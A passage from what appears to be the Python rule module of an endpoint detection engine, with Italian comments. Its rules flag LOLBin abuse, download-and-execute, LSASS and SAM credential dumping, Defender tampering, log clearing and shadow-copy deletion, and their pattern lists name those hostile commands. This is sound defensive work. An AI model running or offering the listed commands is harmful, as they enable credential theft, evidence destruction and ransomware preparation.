            hay = raw_path.lower()
        else:
            hay = ""
    if not hay.strip():
        return RuleResult(triggered=False)
    for pattern in ENCODED_PATTERNS:
        if re.search(pattern, hay):
            return RuleResult(
                triggered=True, severity=SEV_HIGH,
                description=f"Encoded/obfuscated command detected in '{event.process_name}': possible payload.",
                mitre_tactic_id="TA0005", mitre_tactic="Defense Evasion", mitre_technique="Obfuscated Files or Information",
                mitre_technique_id="T1027"
            )
    return RuleResult(triggered=False)


def rule_network_tool(event: EventSchema) -> RuleResult:
    if not event.process_name:
        return RuleResult(triggered=False)
    # Audit: confronto sullo stem (senza estensione): "masscan.exe" deve
    # matchare come "masscan", altrimenti la regola perde meta' dei casi.
    name = _stem(event.process_name.lower().strip())
    if name not in {_stem(t) for t in NETWORK_TOOLS}:
        return RuleResult(triggered=False)
    if event.process_path:
        path_lower = _norm_path(event.process_path)
        for suspicious in SUSPICIOUS_PATHS:
            if suspicious in path_lower:
                return RuleResult(
                    triggered=True, severity=SEV_MEDIUM,
                    description=f"Network tool '{event.process_name}' from suspicious path: '{event.process_path}'.",
                    mitre_tactic_id="TA0007", mitre_tactic="Discovery", mitre_technique="System Network Configuration Discovery",
                    mitre_technique_id="T1016"
                )
    return RuleResult(triggered=False)


def _stem(name: str) -> str:
    """Basename senza estensione: 'powershell.exe' == 'powershell'."""
    b = _base(name)
    for ext in (".exe", ".com", ".dll", ".bat", ".ps1", ".scr"):
        if b.endswith(ext):
            b = b[: -len(ext)]
            break
    return b


def _proc_match(name: str, pattern: str) -> bool:
    return _stem(name) == _stem(pattern)


def rule_suspicious_parent_child(event: EventSchema) -> RuleResult:
    if not event.parent_process_name or not event.process_name:
        return RuleResult(triggered=False)
    # Stem matching: "C:\...\winword.exe" matcha "winword", ma
    # "mywordviewer" non matcha più "word" (era FP col vecchio `in`).
    parent = event.parent_process_name
    child = event.process_name

    for parents, children, sev, desc, ta_tactic, tactic, technique, tech_id in SUSPICIOUS_PARENT_CHILD:
        if any(_proc_match(parent, p) for p in parents):
            # Explorer apre rundll32.exe anche per "Apri con" (shell32.dll,
            # OpenAs_RunDLL): non e' un LOLBin malevolo. Il caso senza
            # command line resta un alert (comportamento dei test).
            if _proc_match(parent, "explorer.exe") and _proc_match(child, "rundll32.exe"):
                cmd = (event.command_line or "").lower()
                if "openas_rundll" in cmd or "shell32.dll" in cmd:
                    continue
            if any(_proc_match(child, c) for c in children):
                return RuleResult(
                    triggered=True, severity=sev,
                    description=desc.format(parent=event.parent_process_name, child=event.process_name),
                    mitre_tactic_id=ta_tactic, mitre_tactic=tactic,
                    mitre_technique=technique, mitre_technique_id=tech_id,
                )
    return RuleResult(triggered=False)


def rule_malware_family(event: EventSchema) -> RuleResult:
    if not event.process_name:
        return RuleResult(triggered=False)
    name = event.process_name.lower().strip()
    name_stripped = name.replace(".exe", "").replace(".dll", "").replace(".bat", "").replace(".ps1", "")

    for keyword, sev, desc, ta_tactic, tech, tech_id in MALWARE_FAMILIES:
        # Audit: match solo a inizio token (niente FP tipo uploader/loader,
        # bitcoin/coin, examiner/miner). " inject" -> "inject" (spazio morto).
        # Audit MITRE: tactic_id = codice invariato (niente "Tactic 0002").
        kw = keyword.strip()
        if re.search(r"(?<![a-z0-9])" + re.escape(kw), name) or \
           re.search(r"(?<![a-z0-9])" + re.escape(kw), name_stripped):
            # La tupla e' (keyword, sev, desc, tactic_id, tactic_name, technique_id).
            return RuleResult(
                triggered=True, severity=sev,
                description=desc.format(name=event.process_name),
                mitre_tactic_id=ta_tactic, mitre_tactic=tech,
                mitre_technique_id=tech_id,
            )
    return RuleResult(triggered=False)


def rule_persistence_path(event: EventSchema) -> RuleResult:
    if not event.process_path:
        return RuleResult(triggered=False)
    path_lower = _norm_path(event.process_path)
    for p_path in PERSISTENCE_PATHS:
        if p_path in path_lower:
            return RuleResult(
                triggered=True, severity=SEV_HIGH,
                description=f"Process '{event.process_name}' installed persistence at: '{event.process_path}'.",
                mitre_tactic_id="TA0003", mitre_tactic="Persistence", mitre_technique="Boot or Logon Autostart Execution",
                mitre_technique_id="T1547"
            )
    return RuleResult(triggered=False)


def _family_match(name: str) -> bool:
    """True se il nome contiene una keyword malware a inizio token
    (stessa semantica di rule_malware_family, riusabile)."""
    for keyword, *_ in MALWARE_FAMILIES:
        kw = keyword.strip()
        if re.search(r"(?<![a-z0-9])" + re.escape(kw), name):
            return True
    return False


def rule_dll_hijack_path(event: EventSchema) -> RuleResult:
    def _susp_dll(path: str | None) -> bool:
        pl = _norm_path(path)
        return pl.endswith(".dll") and any(s in pl for s in SUSPICIOUS_PATHS)

    # Via primaria (audit): moduli caricati dal sensore.
    for mod in event.loaded_modules or []:
        if _susp_dll(mod):
            return RuleResult(
                triggered=True, severity=SEV_HIGH,
                description=f"Possible DLL hijacking: '{mod}' loaded from suspicious path.",
                mitre_tactic_id="TA0005", mitre_tactic="Defense Evasion", mitre_technique="DLL Side-Loading",
                mitre_technique_id="T1574"
            )
    # Via legacy: processo .dll in esecuzione da path sospetto.
    if event.process_path and _susp_dll(event.process_path):
        return RuleResult(
            triggered=True, severity=SEV_HIGH,
            description=f"Possible DLL hijacking: '{event.process_name}' loaded from suspicious path.",
            mitre_tactic_id="TA0005", mitre_tactic="Defense Evasion", mitre_technique="DLL Side-Loading",
            mitre_technique_id="T1574"
        )
    return RuleResult(triggered=False)


def _is_windows_store_pwsh_path(path: str | None) -> bool:
    """Store-installed PowerShell package: legitimate standard install path."""
    path_lower = _norm_path(path)
    return bool(re.match(
        r"^[a-z]:/program files/windowsapps/microsoft\.powershell_[^/]+/",
        path_lower,
    ))


def _is_windows_user_python_path(path: str | None) -> bool:
    """Default per-user python.org install path (Python3xx folder)."""
    path_lower = _norm_path(path)
    return bool(re.match(
        r"^[a-z]:/users/[^/]+/appdata/local/programs/python/python3\d{1,2}/",
        path_lower,
    ))


def _is_windows_program_files_node_path(path: str | None) -> bool:
    """Default Node.js installer path (node.exe only, not arbitrary files)."""
    path_lower = _norm_path(path)
    return bool(re.match(
        r"^[a-z]:/program files(?: \(x86\))?/nodejs/node\.exe$",
        path_lower,
    ))


def _lolbin_in_standard_path(path: str | None) -> bool:
    """Standard system directory for a LOLBin (Windows anywhere, Unix root)."""
    path_lower = _norm_path(path)
    return (
        "/system32/" in path_lower or "/syswow64/" in path_lower
        or _is_windows_store_pwsh_path(path_lower)
        or path_lower.startswith(("/usr/bin/", "/bin/", "/sbin/", "/usr/sbin/"))
    )


def rule_lolbin_usage(event: EventSchema) -> RuleResult:
    if not event.process_name:
        return RuleResult(triggered=False)
    name = event.process_name.lower().strip()
    if name not in LOLBINS or not event.process_path:
        return RuleResult(triggered=False)
    # Standard: dir di sistema Windows ovunque nel path; dir Unix solo a radice
    # ("mingw64/bin" o "/home/x/bin" NON sono standard: devono alertare).
    is_standard = _lolbin_in_standard_path(event.process_path)
    # LOLBin in non-standard path
    if not is_standard:
        return RuleResult(
            triggered=True, severity=SEV_HIGH,
            description=f"LOLBin '{event.process_name}' executed from non-standard path: '{event.process_path}'.",
            mitre_tactic_id="TA0005", mitre_tactic="Defense Evasion", mitre_technique="Signed Binary Proxy Execution",
            mitre_technique_id="T1218"
        )
    # Audit: LOLBin in path standard MA con argomenti di download/esecuzione:
    # il caso classico (certutil -urlcache -f http://...) non deve passare.
    # Per i client di rete (`curl`, `wget`) un URL e' l'uso normale: contano
    # solo il salvataggio su file e il piping verso una shell, altrimenti ogni
    # `curl https://...` diventava un alert HIGH (falso positivo misurato).
    cmd = (event.command_line or "").lower()
    markers = LOLBIN_SUSPICIOUS_ARGS
    if name in _NETWORK_CLIENT_LOLBINS:
        markers = _NETWORK_CLIENT_ABUSE_MARKERS
    if any(a in cmd for a in markers):
        return RuleResult(
            triggered=True, severity=SEV_HIGH,
            description=f"LOLBin '{event.process_name}' with suspicious arguments: '{event.command_line}'.",
            mitre_tactic_id="TA0005", mitre_tactic="Defense Evasion", mitre_technique="Signed Binary Proxy Execution",
            mitre_technique_id="T1218"
        )
    return RuleResult(triggered=False)


def rule_high_thread_count(event: EventSchema) -> RuleResult:
    if event.thread_count is not None and event.thread_count > HIGH_THREAD_COUNT_THRESHOLD:
        return RuleResult(
            triggered=True, severity=SEV_MEDIUM,
            description=f"Process '{event.process_name}' has abnormally high thread count: {event.thread_count}. Possible injection.",
            mitre_tactic_id="TA0005", mitre_tactic="Defense Evasion", mitre_technique="Process Injection",
            mitre_technique_id="T1055"
        )
    return RuleResult(triggered=False)


def _base(name: str) -> str:
    """Basename minuscolo: evita match su path ('C:\\Tools\\x' -> 'x')."""
    n = (name or "").lower().strip().replace("\\", "/")
    return n.rsplit("/", 1)[-1]


def rule_network_beacon(event: EventSchema) -> RuleResult:
    """
    Outbound verso IP pubblici: da SOLO non basta (browser, updater = FP).
    Scatta solo se il processo è anche ad alto rischio (attack tool, LOLBin,
    malware family) o in path sospetto. L'analisi di periodicità vera resta
    nel correlation_engine (variance su 5+ campioni).
    """
    if not event.network_connections:
        return RuleResult(triggered=False)
    name = _base(event.process_name or "")
    # Audit: confronto su stem (i set mescolano "anydesk" e "nmap.exe":
    # "anydesk.exe" non matchava mai). Set completi (mancavano RAT/ransomware).
    stem = _stem(name)
    high_risk = (
        name in LOLBINS or stem in {_stem(t) for t in LOLBINS}
        or stem in {_stem(t) for t in CREDENTIAL_TOOLS}
        or stem in {_stem(t) for t in SCANNER_TOOLS}
        or stem in {_stem(t) for t in EXPLOIT_TOOLS}
        or stem in {_stem(t) for t in POST_EXPLOIT_TOOLS}
        or stem in {_stem(t) for t in RAT_TOOLS}
        or stem in {_stem(t) for t in RANSOMWARE}
        or stem in {_stem(t) for t in INFO_STEALERS}
        or stem in {_stem(t) for t in EVASION_TOOLS}
        or _family_match(stem)
    )
    if name in _NETWORK_CLIENT_LOLBINS:
        # The lab-v1 benign rows (curl in /usr/bin without abusive arguments)
        # showed this rule firing on every routine HTTPS client. A network
        # client is high risk only outside a standard system path or with an
        # abusive command line (file output, pipe to shell, encoded payload).
        cmd = (event.command_line or "").lower()
        abusive = any(m in cmd for m in _NETWORK_CLIENT_ABUSE_MARKERS)
        if not event.process_path or (
            _lolbin_in_standard_path(event.process_path) and not abusive
        ):
            return RuleResult(triggered=False)
        high_risk = True
    elif not high_risk:
        if not event.process_path:
            return RuleResult(triggered=False)
        pl = _norm_path(event.process_path)
        if not any(s in pl for s in SUSPICIOUS_PATHS):
            return RuleResult(triggered=False)
    outbound = []
    for conn in event.network_connections:
        remote = (conn.get("remote", "") or "").strip().strip("[]")
        state = (conn.get("state", "") or "").upper()
        if ":" not in remote or state != "ESTABLISHED":
            continue
        host, port = remote.rsplit(":", 1)
        host = host.strip().strip("[]")
        # Check for public IP (not private ranges)
        if host and not _is_private_ip(host):
            outbound.append(remote)
    if outbound:
        remote_str = "; ".join(outbound[:3])
        return RuleResult(
            triggered=True, severity=SEV_MEDIUM,
            description=f"High-risk process '{event.process_name}' has {len(outbound)} outbound connections: {remote_str}.",
            mitre_tactic_id="TA0011", mitre_tactic="Command and Control", mitre_technique="Application Layer Protocol",
            mitre_technique_id="T1071"
        )
    return RuleResult(triggered=False)


def rule_persistence_autorun(event: EventSchema) -> RuleResult:
    """Detect processes named like common persistence mechanisms."""
    if not event.process_name:
        return RuleResult(triggered=False)
    name = event.process_name.lower().strip()
    persistence_names = {
        "svch0st.exe", "scvhost.exe",
        "sysupdate.exe", "winupdate.exe", "microsofupdate.exe",
        "googledeupdate.exe", "adobeflashupdate.exe", "javupdate.exe",
        "mssecsvc.exe", "mssecsvc",
    }
    if name in persistence_names:
        return RuleResult(
            triggered=True, severity=SEV_HIGH,
            description=f"Suspicious persistence-like process name: '{event.process_name}'.",
            mitre_tactic_id="TA0003", mitre_tactic="Persistence", mitre_technique="Boot or Logon Autostart Execution",
            mitre_technique_id="T1547"
        )
    # Audit: varianti a 1 carattere (svch0sts.exe) aggiravano il set esatto.
    # Scatta solo fuori dai path di sistema: il vero svchost.exe di System32
    # (distanza 1 da svch0st) non deve mai alertare.
    #
    # Il path deve essere NOTO: `_in_standard_path("")` e' False, quindi con
    # path vuoto il ramo fuzzy concludeva "fuori dai path di sistema" e
    # segnalava il svchost.exe LEGITTIMO di Windows. Non e' teorico: il
    # sensore non riesce a leggere il path dei processi di sistema (svchost
    # gira come SYSTEM in un'altra sessione) e l'alert scattava ogni ora su
    # ogni macchina Windows, una volta scaduta la soppressione. Il ramo fuzzy
    # e' un'euristica su un'euristica: senza il dato del path non si accende.
    stem = _stem(name)
    if event.process_path and not _in_standard_path(event.process_path):
        for bad in {_stem(b) for b in persistence_names} | {"svchost", "scvhosts"}:
            if _lev(stem, bad) <= 1:
                return RuleResult(
                    triggered=True, severity=SEV_HIGH,
                    description=f"Suspicious persistence-like process name (variant of '{bad}'): '{event.process_name}'.",
                    mitre_tactic_id="TA0003", mitre_tactic="Persistence", mitre_technique="Boot or Logon Autostart Execution",
                    mitre_technique_id="T1547"
                )
    return RuleResult(triggered=False)


# ── Persistenza e discovery viste dalla COMMAND LINE ────────────────────
# Perché servivano: la persistenza era coperta solo dallo snapshot read-only
# all'avvio (evidenza, non alert) e dal match sul NOME del processo. Un Run key
# scritto a runtime, o una scheduled task creata, non generavano nulla — e sono
# i due modi piu' comuni di restare sulla macchina. L'azione sta negli
# argomenti, non nel nome del binario: `reg.exe` e `schtasks.exe` sono binari di
# sistema legittimi.

_RUN_KEY_PATHS = (
    "\\currentversion\\run",
    "\\currentversion\\runonce",
    "\\currentversion\\policies\\explorer\\run",
)
# Solo verbi che SCRIVONO: `reg query` (lettura) non deve scattare.
_REG_WRITE_MARKERS = (
    " add ", "set-itemproperty", "new-itemproperty", "reg import", "reg copy",
)
_TASK_WRITE_MARKERS = ("/create", "-create", "/change")
# Azione della task che esegue codice invece di un programma: peggio.
_TASK_SCRIPT_ACTIONS = (
    "powershell", "pwsh", "cmd.exe", "cmd /c", "wscript", "cscript",
    "mshta", "rundll32", "regsvr32", ".ps1", ".vbs", ".js",
)
# (sottostringa normalizzata, id tecnica, nome tecnica). Gli id sono espliciti
# e non derivati dal nome: "Account Discovery" e' T1087, non T1069.
_DISCOVERY_COMMANDS = (
    ("whoami /all", "T1033", "System Owner/User Discovery"),
    ("whoami /user", "T1033", "System Owner/User Discovery"),
    ("whoami /priv", "T1069", "Permission Groups Discovery"),
    ("whoami /groups", "T1069", "Permission Groups Discovery"),
    ("net user", "T1087", "Account Discovery"),
    ("net group", "T1069", "Permission Groups Discovery"),
    ("net localgroup", "T1069", "Permission Groups Discovery"),
    ("net accounts", "T1087", "Account Discovery"),
    ("quser", "T1033", "System Owner/User Discovery"),
    ("query user", "T1033", "System Owner/User Discovery"),
)


def rule_autorun_registry_write(event: EventSchema) -> RuleResult:
    """Scrittura di una chiave Run/RunOnce (persistenza a ogni logon).

    La lettura (`reg query`) e gli altri usi del registro non scattano: serve
    insieme la chiave di autorun E un verbo di scrittura. Gli installer
    legittimi che scrivono un Run key sono elencati tra le eccezioni della
    regola, perche' e' l'unico caso in cui questa detection fa rumore.
    """
    cmd = (event.command_line or "").lower()
    if not cmd:
        return RuleResult(triggered=False)
    if not any(k in cmd for k in _RUN_KEY_PATHS):
        return RuleResult(triggered=False)
    if not any(w in cmd for w in _REG_WRITE_MARKERS):
        return RuleResult(triggered=False)
    return RuleResult(
        triggered=True, severity=SEV_HIGH,
        description=(f"Autorun registry key written by '{event.process_name}': "
                     f"'{event.command_line[:200]}'."),
        mitre_tactic_id="TA0003", mitre_tactic="Persistence",
        mitre_technique="Registry Run Keys / Startup Folder",
        mitre_technique_id="T1547.001",
    )


def rule_scheduled_task_creation(event: EventSchema) -> RuleResult:
    """Creazione di una scheduled task: persistenza che non richiede riavvii.

    `schtasks /query` (lettura) non scatta. Se l'azione lancia un interprete di
    script o un LOLBin invece di un programma, la severity sale: una task che
    esegue PowerShell e' il modo piu' diretto per sopravvivere alla chiusura
    della sessione.
    """
    cmd = (event.command_line or "").lower()
    if not cmd:
        return RuleResult(triggered=False)
    creates = "/create" in cmd or "-create" in cmd
    changes = "/change" in cmd
    if not (creates or changes):
        return RuleResult(triggered=False)
    script_action = any(a in cmd for a in _TASK_SCRIPT_ACTIONS)
    # `/change` da solo e' amministrazione normale (disabilitare la deframmentazione
    # pianificata): per contare deve cambiare l'azione (`/tr`) o lanciare uno
    # script. `/create` resta persistenza a tutti gli effetti.
    if changes and not creates and not script_action and "/tr" not in cmd:
        return RuleResult(triggered=False)
    return RuleResult(
        triggered=True,
        severity=SEV_CRITICAL if script_action else SEV_HIGH,
        description=(f"Scheduled task created by '{event.process_name}'"
                     f"{' running a script interpreter' if script_action else ''}: "
                     f"'{event.command_line[:200]}'."),
        mitre_tactic_id="TA0003", mitre_tactic="Persistence",
        mitre_technique="Scheduled Task/Job",
        mitre_technique_id="T1053.005",
    )


def rule_discovery_commands(event: EventSchema) -> RuleResult:
    """Recon locale: enumerazione di utenti, gruppi e privilegi.

    Da sola e' una ricognizione (MEDIUM): nel contesto di una catena di attacco
    e' il passo che precede l'escalation. Un `whoami` nudo non scatta — lo
    usano ovunque build e installer — servono le forme di enumerazione
    (`/all`, `/priv`, `net user` senza argomenti).
    """
    # Normalizzazione: gli argomenti arrivano con l'estensione (`whoami.exe
    # /all`), quindi senza toglierla nessun confronto scritto in modo naturale
    # (`whoami /all`) matchava mai. Il collasso degli spazi copre gli attacchi
    # di spaziatura banali (`whoami    /all`).
    raw = " ".join((event.command_line or "").lower().replace('"', " ").split())
    if not raw:
        return RuleResult(triggered=False)
    # Gli agenti riportano spesso il path completo tra virgolette
    # (`"C:\\windows\\system32\\net.exe" user`): riduci il primo token al
    # solo nome senza estensione, cosi' "net user" e' confrontabile.
    first, _, rest = raw.partition(" ")
    first_base = first.replace("\\", "/").rsplit("/", 1)[-1]
    if first_base.endswith(".exe"):
        first_base = first_base[:-4]
    if first_base == "net1":
        first_base = "net"
    cmd = re.sub(r"\.exe\b", "", " ".join(f"{first_base} {rest}".split()))
    if not cmd:
        return RuleResult(triggered=False)
    name = (event.process_name or "").lower()
    if name not in ("whoami.exe", "whoami", "net.exe", "net1.exe", "net",
                    "quser.exe", "query.exe", "query"):
        return RuleResult(triggered=False)
    for needle, technique_id, technique in _DISCOVERY_COMMANDS:
        if needle in cmd:
            return RuleResult(
                triggered=True, severity=SEV_MEDIUM,
                description=(f"Reconnaissance command '{needle}' executed by "
                             f"'{event.process_name}': '{event.command_line[:200]}'."),
                mitre_tactic_id="TA0007", mitre_tactic="Discovery",
                mitre_technique=technique,
                mitre_technique_id=technique_id,
            )
    return RuleResult(triggered=False)


# ── Manomissione dei controlli e distruzione delle evidenze ─────────────
# Perché servono: la batteria di tecniche "difficili" (azioni di un operatore
# reale, non nomi di tool noti) ha misurato 6 detection mancate su 18, e
# quattro erano la stessa idea — spegnere ciò che osserva (AV, log, firewall)
# o distruggere ciò da cui si ripristina (backup, shadow copy, recovery).
# Non sono tecniche esotiche: sono il primo passo dopo l'accesso, e senza una
# regola dedicata Aegis era cieco esattamente lì. L'azione sta negli argomenti:
# `wevtutil`, `bcdedit`, `sc` sono binari di sistema legittimi.

# Prodotti/servizi di sicurezza: si riconoscono dal nome del servizio, non dal
# nome del processo che li tocca.
_SECURITY_SERVICES = (
    "windefend", "wdnissvc", "sense", "msmpeng", "mpssvc",
    "csfalconservice", "csagent", "crowdstrike", "sophos", "savservice",
    "mcshield", "mcafee", "ekrn", "avast", "avp", "avgnt", "trendmicro",
    "carbonblack", "cbdefense", "sentinelone", "sentinelagent",
)
# Verbi che FERMANO o DISABILITANO un servizio. `sc config <svc> start= auto`
# (riattivazione) non deve scattare: per quel verbo si pretende che il nuovo
# stato sia disabled/demand.
_SERVICE_STOP_MARKERS = (
    "sc stop", "sc delete", "net stop", "stop-service", "set-service",
    "remove-service",
)
_SECURITY_PROCESS_KILL = ("taskkill", "stop-process", "kill ")
# Protezioni ed esclusioni di Defender.
_DEFENDER_TAMPER_MARKERS = (
    "disablerealtimemonitoring", "disableioavprotection",
    "disablebehaviormonitoring", "disablescriptscanning",
    "disableblockatfirstseen", "disableantispyware", "disableantivirus",
    "-exclusionpath", "-exclusionprocess", "-exclusionextension",
    "-disableintrusionpreventionsystem", "-disablesandbox",
)
# Cancellazione delle tracce nei log (T1070.001).
_LOG_CLEAR_MARKERS = (
    "wevtutil cl", "wevtutil clear-log", "clear-eventlog", "remove-eventlog",
    "/e:false", "wevtutil sl",
)
# Distruzione del ripristino: backup, shadow copy, recovery (T1490).
_RECOVERY_DESTRUCTION = (
    "recoveryenabled no", "bootstatuspolicy ignoreallfailures",
    "wbadmin delete catalog", "wbadmin delete systemstatebackup",
    "vssadmin delete shadows", "vssadmin resize shadowstorage",
    "delete shadows /all", "diskshadow",
)


def rule_security_control_tampering(event: EventSchema) -> RuleResult:
    """Spegnere o accecare i controlli di sicurezza (T1562 Impair Defenses).

    Copre i tre modi pratici: disabilitare/fermare il servizio di un prodotto
    di sicurezza, ucciderne il processo, e togliere le protezioni o aggiungere
    esclusioni a Defender. Il firewall spento e i criteri di audit azzerati
    rientrano nella stessa tecnica.

    Non scatta su un servizio di sicurezza *riattivato* (`sc config ... start=
    auto`) né sull'ispezione dello stato (`sc query`, `net start` senza argomenti).
    """
    cmd = " ".join((event.command_line or "").lower().split())
    cmd = re.sub(r"\.exe\b", "", cmd)
    if not cmd:
        return RuleResult(triggered=False)

    def _fire(reason: str, severity: str = SEV_HIGH) -> RuleResult:
        return RuleResult(
            triggered=True, severity=severity,
            description=(f"Security control tampering ({reason}) by "
                         f"'{event.process_name}': '{event.command_line[:200]}'."),
            mitre_tactic_id="TA0005", mitre_tactic="Defense Evasion",
            mitre_technique="Impair Defenses", mitre_technique_id="T1562",
        )

    touches_security_product = any(s in cmd for s in _SECURITY_SERVICES)
    if touches_security_product:
        if any(m in cmd for m in _SERVICE_STOP_MARKERS):
            return _fire("security service stopped/disabled", SEV_CRITICAL)
        if "sc config" in cmd and any(w in cmd for w in ("disabled", "demand")):
            return _fire("security service set to disabled", SEV_CRITICAL)
        if any(k in cmd for k in _SECURITY_PROCESS_KILL):
            return _fire("security product process terminated", SEV_CRITICAL)

    if "mppreference" in cmd and any(m in cmd for m in _DEFENDER_TAMPER_MARKERS):
        return _fire("Defender protection disabled or exclusion added", SEV_CRITICAL)

    # Firewall: `netsh advfirewall set ... state off`, `netsh firewall set
    # opmode disable`, `Set-NetFirewallProfile -Enabled false`.
    if "firewall" in cmd or "netfirewallprofile" in cmd:
        if "state off" in cmd or "opmode disable" in cmd or "-enabled false" in cmd \
                or "-enabled 0" in cmd:
            return _fire("host firewall disabled")

    # Criteri di audit azzerati: senza audit policy gli eventi non vengono
    # nemmeno generati (T1562.002), quindi è più grave di cancellarli.
    if "auditpol" in cmd and ("/clear" in cmd or "remove" in cmd):
        return _fire("audit policy cleared", SEV_CRITICAL)

    return RuleResult(triggered=False)


def rule_event_log_clearing(event: EventSchema) -> RuleResult:
    """Cancellazione o disattivazione dei log di Windows (T1070.001).

    Distinta dal tampering: qui non si spegne il controllo, si distrugge
    l'evidenza già raccolta. È il gesto che rende impossibile l'indagine, e per
    questo è CRITICAL anche da solo.
    """
    cmd = " ".join((event.command_line or "").lower().split())
    cmd = re.sub(r"\.exe\b", "", cmd)
    if not cmd or not any(m in cmd for m in _LOG_CLEAR_MARKERS):
        return RuleResult(triggered=False)
    return RuleResult(
        triggered=True, severity=SEV_CRITICAL,
        description=(f"Windows event log cleared or disabled by "
                     f"'{event.process_name}': '{event.command_line[:200]}'."),
        mitre_tactic_id="TA0005", mitre_tactic="Defense Evasion",
        mitre_technique="Indicator Removal: Clear Windows Event Logs",
        mitre_technique_id="T1070.001",
    )


def rule_recovery_destruction(event: EventSchema) -> RuleResult:
    """Distruzione di backup e shadow copy (T1490 Inhibit System Recovery).

    `bcdedit /set recoveryenabled no` toglie il ripristino, `wbadmin delete
    catalog` elimina il catalogo dei backup e `vssadmin delete shadows` le
    copie shadow. Insieme sono la preparazione di un ransomware: quando la
    cifratura parte non esiste più nulla da cui recuperare.
    """
    cmd = " ".join((event.command_line or "").lower().split())
    cmd = re.sub(r"\.exe\b", "", cmd)
    if not cmd:
        return RuleResult(triggered=False)
    # `wmic shadowcopy delete` e l'equivalente WMI in PowerShell: serve sia il
    # riferimento alla shadow copy sia il verbo di cancellazione.
    wmi_shadow_delete = ("win32_shadowcopy" in cmd or "shadowcopy" in cmd) \
        and ("delete" in cmd or "remove-wmiobject" in cmd)
    if not wmi_shadow_delete and not any(m in cmd for m in _RECOVERY_DESTRUCTION):
        return RuleResult(triggered=False)
    return RuleResult(
        triggered=True, severity=SEV_CRITICAL,
        description=(f"System recovery destroyed (backup/shadow copy/recovery) by "
                     f"'{event.process_name}': '{event.command_line[:200]}'."),
        mitre_tactic_id="TA0040", mitre_tactic="Impact",
        mitre_technique="Inhibit System Recovery", mitre_technique_id="T1490",
    )


def rule_kernel_module_change(event: EventSchema) -> RuleResult:
    """Cambio nella lista dei moduli del kernel (S3, T1547.006).

    L'evento e' un'osservazione host del poll su /proc/modules, non un evento
    di processo: non ha loader PID. Un modulo che compare e' persistenza
    potenziale; un modulo che sparisce dalla lista e' piu' raro e puo' essere
    uno scaricamento legittimo o un rootkit che si nasconde, quindi pesa HIGH.
    La regola non inventa il percorso: se il kernel non lo espone, lo dice.
    """
    if event.event_type != "KERNEL_MODULE_CHANGE":
        return RuleResult(triggered=False)
    name = (event.module_name or "").strip()
    action = (event.module_action or "").strip().lower()
    if not name or action not in ("added", "removed"):
        return RuleResult(triggered=False)
    count = event.module_count
    snapshot = f"snapshot={count} modules" if count else "snapshot size unavailable"
    path = (event.module_load_path or "").strip()
    path_note = (f"load_path={path}" if path else
                 "load_path unavailable (not exposed by /proc/modules)")
    if action == "removed":
        severity = SEV_HIGH
        detail = "disappeared from /proc/modules (unload or list tampering)"
    else:
        severity = SEV_MEDIUM
        detail = "loaded into the kernel"
    return RuleResult(
        triggered=True, severity=severity,
        description=(f"Kernel module '{name}' {detail} ({snapshot}); {path_note}."),
        mitre_tactic_id="TA0003", mitre_tactic="Persistence",
        mitre_technique="Kernel Modules and Extensions",
        mitre_technique_id="T1547.006",
    )


def _cmd(event: EventSchema) -> str:
    return str(getattr(event, "command_line", None) or "").strip()


def _proc(event: EventSchema) -> str:
    return str(getattr(event, "process_name", None) or "").strip().lower()


def _base_name_lower(event: EventSchema) -> str:
    name = _proc(event).replace("\\", "/").rsplit("/", 1)[-1]
    for ext in (".exe", ".com", ".dll", ".bat", ".cmd", ".ps1", ".scr"):
        if name.endswith(ext):
            return name[: -len(ext)]
    return name


def rule_download_execute(event: EventSchema) -> RuleResult:
    """Download-and-execute in un solo comando (T1105/T1059)."""
    cmd = _cmd(event)
    if not cmd:
        return RuleResult(triggered=False)
    low = f" {cmd.lower()} "
    download = any(m in low for m in (
        "downloadstring", "downloadfile", "invoke-webrequest",
        "certutil -urlcache", "bitsadmin /transfer", "start-bitstransfer",
    )) or bool(re.search(r"\b(?:iwr|curl(?:\.exe)?|wget(?:\.exe)?)\b", low))
    execute = any(m in low for m in (
        "| iex", "|iex", "invoke-expression", "iex(", "| bash", "| sh",
        "|bash", "|sh", "-encodedcommand", " -enc ", " -e ", "mshta http",
        "mshta https", "chmod +x", "&& powershell", "&& cmd",
    ))
    if not (download and execute):
        return RuleResult(triggered=False)
    return RuleResult(
        triggered=True, severity=SEV_HIGH, confidence="high",
        description=f"Download-and-execute command line on '{event.process_name}': '{cmd[:220]}'.",
        mitre_tactic_id="TA0011", mitre_tactic="Command and Control",
        mitre_technique="Ingress Tool Transfer", mitre_technique_id="T1105",
    )


def rule_credential_dump(event: EventSchema) -> RuleResult:
    """Accesso a LSASS/SAM/NTDS tramite command line (T1003)."""
    cmd = _cmd(event)
    if not cmd:
        return RuleResult(triggered=False)
    low = cmd.lower()
    lsass_dump = "lsass" in low and any(m in low for m in (
        "procdump", "comsvcs.dll", "minidump", "mdump", "dump", "sekurlsa",
        "mimikatz", "minidumpwritedump", "dumpless",
    ))
    sam_dump = any(m in low for m in (
        "reg save hklm\\sam", "reg.exe save hklm\\sam",
        "reg save hklm\\security", "reg.exe save hklm\\security",
        "ntdsutil", "secretsdump", "pwdump", "vssadmin",
    )) and any(m in low for m in (r"\sam", "/sam", "hklm\\security",
                                    "ntds.dit", "ntds", "copy "))
    if not (lsass_dump or sam_dump):
        return RuleResult(triggered=False)
    return RuleResult(
        triggered=True, severity=SEV_HIGH, confidence="high",
        description=f"Credential store access (LSASS/SAM/NTDS) by '{event.process_name}': '{cmd[:220]}'.",
        mitre_tactic_id="TA0006", mitre_tactic="Credential Access",
        mitre_technique="OS Credential Dumping", mitre_technique_id="T1003",
    )


def rule_service_creation(event: EventSchema) -> RuleResult:
    """Creazione servizio persistente (sc create/New-Service/systemd)."""
    cmd = _cmd(event)
    if not cmd:
        return RuleResult(triggered=False)
    low = cmd.lower()
    patterns = (
        r"\bsc(?:\.exe)?\s+(?:\\\\[^\s]+\s+)?create\b",
        r"\bnew-service\b", r"\bsc\.exe\s+create\b",
        r"\bsystemctl\s+(?:enable|link)\b",
        r"\blaunchctl\s+(?:load|bootstrap|enable)\b",
    )
    if not any(re.search(p, low) for p in patterns):
        return RuleResult(triggered=False)
    return RuleResult(
        triggered=True, severity=SEV_MEDIUM, confidence="medium",
        description=f"Service persistence creation by '{event.process_name}': '{cmd[:220]}'.",
        mitre_tactic_id="TA0003", mitre_tactic="Persistence",
        mitre_technique="Create or Modify System Process", mitre_technique_id="T1543",
    )


def rule_system_binary_masquerade(event: EventSchema) -> RuleResult:
    """Nome di binario Windows critico eseguito fuori da System32/SysWOW64."""
    path = _norm_path(event.process_path)
    if not path:
